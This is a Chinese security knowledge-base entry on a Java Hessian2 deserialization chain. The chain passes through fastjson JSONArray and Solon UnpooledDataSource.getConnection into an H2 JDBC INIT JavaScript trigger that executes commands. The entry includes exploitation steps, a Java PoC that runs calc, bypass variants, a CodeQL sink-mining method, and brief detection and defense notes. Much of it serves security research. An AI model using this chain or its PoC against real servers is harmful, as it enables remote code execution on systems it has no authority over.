---
id: web-java-deser-hessian-jsonarray-tostring-solon-datasource-h2-init
title: Hessian2 反序列化后调 toString：fastjson JSONArray 触发 Solon UnpooledDataSource.getConnection 打 H2 INIT JavaScript RCE
type: scenario
domain: web
path: web/java/deserialization/hessian
technique: hessian-tostring-fastjson-jsonarray-solon-datasource-h2-init
tags:
- java
- deserialization
- hessian
- fastjson
- jsonarray
- tostring
- getter
- jdbc
- solon
- h2
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1046
  verified_at: '2026-12-10T16:38:42+08:00'
  notes: 已对照原文ez-solon节与图01 CodeQL结果核对：Hessian2入口调用toString、fastjson JSONArray触发UnpooledDataSource.getConnection、H2 INIT javascript触发器均与原文PoC一致；H2 2.2.224为测试环境非受影响版本；未复跑PoC
url: /docs/web/java/deserialization/hessian/web-java-deser-hessian-jsonarray-tostring-solon-datasource-h2-init/
draft: false
kb_aliases:
- Hessian toString fastjson JSONArray 触发 getter
- Solon UnpooledDataSource getConnection
- 数据源 getter 当 JDBC URL 注入 sink
- CodeQL getConnection getter sink 挖掘
- H2 INIT javascript 触发器
---

## 一句话结论

当 Hessian2 反序列化接口对 `readObject()` 的返回值调用 `toString()`、且防护只做 Hessian 类黑名单时，让返回值成为内含 Solon `UnpooledDataSource` 的 fastjson `JSONArray`：`JSONArray.toString()` 走 fastjson 序列化并逐个反射调用元素 getter，`UnpooledDataSource.getConnection()` 把攻击者写入的 `url` 字段交给 `DriverManager.getConnection`，H2 的 `INIT=CREATE TRIGGER ... AS $$//javascript ...$$` 在建立连接时用 JS 引擎执行命令；`getConnection` 这类「getter 里带 JDBC 建连」的方法本身就是通用 sink，可用 CodeQL 按方法体调用 `getConnection` 批量挖掘后再按 Hessian 黑名单筛选。

## 原理

- **入口与触发点**：Controller 直接 `new Hessian2Input(input).readObject()` 后调用 `object.toString()`（业务代码主动触发 toString 的反序列化入口）。Hessian 侧只受类名黑名单约束；fastjson 的 `com.alibaba.fastjson.JSONArray` 与 Solon 数据源类通常不在 Hessian 黑名单内。
- **fastjson JSONArray 是 getter 触发器**：`JSONArray.toString()` 调用 `JSON.toJSONString(this)`，对 List 的每个非基础类型元素用 `JavaBeanSerializer`/`ASMSerializer` 序列化，按 JavaBean 约定反射调用元素全部 public 无参 getter；`getConnection()` 的命名与签名正好符合该约定。
- **sink 类本身**：`org.noear.solon.data.util.UnpooledDataSource.getConnection()` 实现为 `this.username == null ? DriverManager.getConnection(this.url) : DriverManager.getConnection(this.url, this.username, this.password)`，`url/username/password` 都是实例字段，反序列化时由攻击者完全还原；反射调用 getter 就等价于发起一次攻击者指定 URL 的 JDBC 连接。
- **Hessian 非 Serializable 放行**：`UnpooledDataSource` 未实现 `Serializable`，需开启 `Hessian2Output.getSerializerFactory().setAllowNonSerializable(true)` 让 Hessian 按字段直写对象；原文还把 `logWriter` 字段置 null，避免无关字段带入序列化流。
- **H2 收尾**：`jdbc:h2:mem:test;MODE=MSSQLServer;init=CREATE TRIGGER shell3 BEFORE SELECT ON INFORMATION_SCHEMA.TABLES AS $$//javascript ...$$`。H2 在连接初始化时执行 `INIT` 的 SQL 建触发器，MODE=MSSQLServer 下初始化阶段查询 `INFORMATION_SCHEMA.TABLES` 即触发 BEFORE SELECT 触发器；`//javascript` 让 H2 用 JDK 自带 JS 引擎（JDK8–14 的 Nashorn/GraalJS）编译触发器体，JS 内可直接访问 java 类调用 `Runtime.getRuntime().exec`。原文环境为 H2 2.2.224，JDK15+ 无内置 JS 引擎时该分支失效。
- **sink 挖掘方法**：CodeQL 查询「public、无参、fromSource、方法体里调用名为 getConnection 的方法的 get 前缀方法」，结果涵盖 `AbstractRoutingDataSource`、`DataSourceWrapper`、`UnpooledDataSource` 等数据源类的 `getConnection`；再对照目标 Hessian 反序列化黑名单（如 marshalsec 风格的 disallowed 类名单）挑出未被封禁的类作为 sink。
- **为什么整链成立**：toString 是正常业务代码调用，fastjson 序列化是合法的 getter 访问，DataSource.getConnection 的语义就是「用字段里的 URL 建连」；危险参数（INIT/触发器）由 H2 驱动在连接阶段执行，攻击面完全在反序列化数据里。

## 触发条件

- 存在 Hessian2 反序列化入口（自写 `Hessian2Input`、HessianServlet、Dubbo 等），且代码或框架会对反序列化结果调用 `toString()`（或存在等价的 getter/序列化触发面）。
- classpath 含 fastjson 与 solon-data（`org.noear.solon.data.util.UnpooledDataSource`），或任意其它「无参 getter 里调用 `DriverManager.getConnection`/`driver.connect`」的数据源/业务类。
- Hessian 反序列化启用了非 Serializable 放行，且黑名单未覆盖 `com.alibaba.fastjson.JSONArray/JSONObject`、所选数据源类与 H2 驱动。
- classpath 有 H2 驱动，JDK 带可用 JS 引擎，目标可执行子进程；H2 版本支持 `INIT` 与 `//javascript` 触发器（原文 2.2.224 环境验证）。

## 利用步骤

1. 源码/CodeQL 检索无参 getter 中调用 `getConnection` 的类，按目标 Hessian 黑名单过滤，选定 sink（本例 Solon `UnpooledDataSource`）。
2. 实例化 sink 并写入恶意 `url`（H2 INIT JS 触发器），其余参数随意；清理会干扰序列化的字段（如 `logWriter=null`）。
3. 构造 `JSONArray` 并把 sink 对象放入（`JSONObject` 作为外层容器同样可行）。
4. 用 `Hessian2Output`（`SerializerFactory` 开 `allowNonSerializable`）序列化并 Base64，作为参数提交到 Hessian 接口。
5. 服务端 `readObject` 返回 JSONArray 后调用 `toString()` → fastjson 调用 `UnpooledDataSource.getConnection()` → `DriverManager.getConnection` → H2 INIT → 触发器 JS → 命令执行。

## PoC

```java
String url = "jdbc:h2:mem:test;MODE=MSSQLServer;init=CREATE TRIGGER shell3 BEFORE SELECT ON INFORMATION_SCHEMA.TABLES AS $$//javascript\n"
        + "java.lang.System.setSecurityManager(null)\n"
        + "java.lang.Runtime.getRuntime().exec('calc')\n$$";
UnpooledDataSource ds = new UnpooledDataSource(url, "", "", "java.sql.DriverManager");
setFieldValue(ds, "logWriter", null);

JSONArray arr = new JSONArray();
arr.add(ds);

ByteArrayOutputStream bos = new ByteArrayOutputStream();
Hessian2Output out = new Hessian2Output(bos);
out.setSerializerFactory(new SerializerFactory());
out.getSerializerFactory().setAllowNonSerializable(true);
out.writeObject(arr);
out.close();
// Base64(bos.toByteArray()) 作为 data 参数提交；服务端 readObject().toString() 触发
```

原文在本地 main 中以同样对象图做了序列化/反序列化验证，未在远端目标复跑。

## 变体与关联

- 同 sink 模式的其它数据源类清单（MysqlDataSource、mchange/c3p0 DriverManagerDataSource、PGSimpleDataSource）：[[web-java-deser-getter-bridge-jdbc-datasource-getconnection-sink]]；hutool `PooledDSFactory.getDataSource`：[[web-java-deser-hutool-pooleddsfactory-getdatasource-h2-runscript]]。
- 触发面变体：原生反序列化 + `BadAttributeValueExpException`（同上表卡）；Hessian 类型化 Map + hutool JSONObject.put 的 toString 触发：[[web-java-deser-hessian-typed-map-jsonobject-wrap-tostring]]；Jackson POJONode/EventListenerList 等任意 toString/getter 触发面。
- H2 收尾变体：`INIT` 单语句限制与 RUNSCRIPT/JS 触发器：[[web-java-component-h2-init-single-statement-trace-stacked-alias-groovy]]；数据源测试入口的同类 JS 触发器：[[web-java-component-jimureport-testconnection-jdbc-h2-javascript-trigger-rce]]；H2 JDBC URL INIT CREATE ALIAS：[[web-java-deserialization-h2-jdbc-init-create-alias-rce]]。
- 边界：Hessian 黑名单若覆盖 fastjson 容器类或数据源类、禁止 allowNonSerializable、禁止反射调用 getter 时不成立；JDK15+ 无 Nashorn 时 `//javascript` 失效，可换 CREATE ALIAS 源码/静态方法等收尾，或换其它 JDBC URL 玩法（MySQL autoDeserialize、pg socketFactory 等）。

## 检测与防御

- 检测：Hessian 流中出现 `com.alibaba.fastjson.JSONArray/JSONObject` 与 `org.noear.solon.data.util.UnpooledDataSource`（或其它 DataSource 类）组合；反序列化栈上 `readObject` 之后紧跟 `JSON.toJSONString` → `DataSource.getConnection`/`DriverManager.getConnection`；JDBC URL 含 `INIT=`、`CREATE TRIGGER`、`//javascript`；随后异常子进程或外连。
- 防御：Hessian 用 `SerializerFactory` 白名单/黑名单覆盖 fastjson 容器类与数据源类；关闭 `allowNonSerializable` 或对非 Serializable 类型单独限制；不要对反序列化结果直接 `toString()`；H2 生产环境禁用 `INIT`/`CREATE ALIAS`/`CREATE TRIGGER` 且不部署 JS 引擎；JEP 290/ObjectInputFilter 与最小化反射面。
